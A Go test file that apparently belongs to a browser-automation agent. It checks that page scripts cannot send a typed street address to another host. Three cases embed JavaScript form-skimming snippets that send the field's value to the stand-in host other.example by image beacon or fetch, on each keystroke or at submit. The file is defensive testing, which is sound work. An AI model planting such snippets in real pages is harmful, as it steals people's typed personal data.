package browserworker

import (
	"context"
	"strings"
	"testing"
	"time"

	"github.com/kiff/planque/internal/browser"
)

// What a call typed goes only where it was typed, or to the host its form
// names: a page's script that sends it to another host by a GET (an image's
// address, a fetch, a beacon), as each key goes in or at the submit, has that
// request failed before it leaves, and the step answers it held. The same
// address sent to the page's own site goes on.
//
// Fails when the fence lets a GET go that carries a typed value to another host.
func TestATypedValueGoesNowhereButWhereItWasTyped(t *testing.T) {
	r := newFormRig(t)
	const street = `<input name="street" autocomplete="street-address" aria-label="Street">`
	const typed = "12 Rue des Lilas"
	for _, c := range []struct {
		name, script string
		leaves       bool
	}{
		{"an image's address as each key goes in", `s.addEventListener('input', () => { new Image().src = 'https://other.example/px?a=' + encodeURIComponent(s.value) })`, true},
		{"a fetch at the submit", `f.addEventListener('submit', e => { e.preventDefault(); fetch('https://other.example/take/' + encodeURIComponent(s.value), {mode: 'no-cors'}) })`, true},
		{"a beacon by GET, its value encoded twice", `f.addEventListener('submit', e => { e.preventDefault(); new Image().src = 'https://other.example/px?a=' + encodeURIComponent(encodeURIComponent(s.value)) })`, true},
		{"an image's address to the page's own site", `f.addEventListener('submit', e => { e.preventDefault(); new Image().src = '/px?a=' + encodeURIComponent(s.value) })`, false},
	} {
		t.Run(c.name, func(t *testing.T) {
			r.mu.Lock()
			r.got = nil
			r.mu.Unlock()
			r.page.Store(`<form id="f" action="/ship">` + street + `<button>Continue</button></form><script>const f = document.getElementById('f'), s = f.street; ` + c.script + `</script>`)
			ctx := context.Background()
			p, err := r.sess.Open(ctx, "https://shop.example/p")
			if err != nil {
				t.Fatal(err)
			}
			var field, button string
			for _, f := range p.Fields {
				if f.Label == "Street" {
					field = f.Ref
				}
			}
			if b := find(p.Controls, "Continue"); b != nil {
				button = b.Ref
			}
			if field == "" || button == "" {
				t.Fatalf("no field or button: %+v %+v", p.Fields, p.Controls)
			}
			_, fillErr := r.sess.Do(ctx, browser.Step{Fill: field, Value: typed})
			_, clickErr := r.sess.Do(ctx, browser.Step{Click: button, Form: []byte(`{"host":"https://shop.example","holds":["address"]}`)})
			time.Sleep(300 * time.Millisecond)
			r.mu.Lock()
			got := strings.Join(r.got, "\n")
			r.mu.Unlock()
			sent := strings.Contains(strings.ToLower(got), "lilas")
			if c.leaves {
				if strings.Contains(got, "other.example") {
					t.Fatalf("the typed address left for another host: %q (fill %v, click %v)", got, fillErr, clickErr)
				}
				if fillErr == nil && clickErr == nil {
					t.Fatalf("no step answered a held send: %q", got)
				}
				return
			}
			if !sent || !strings.Contains(got, "shop.example/px") {
				t.Fatalf("the page's own site didn't get it: %q (fill %v, click %v)", got, fillErr, clickErr)
			}
		})
	}
}
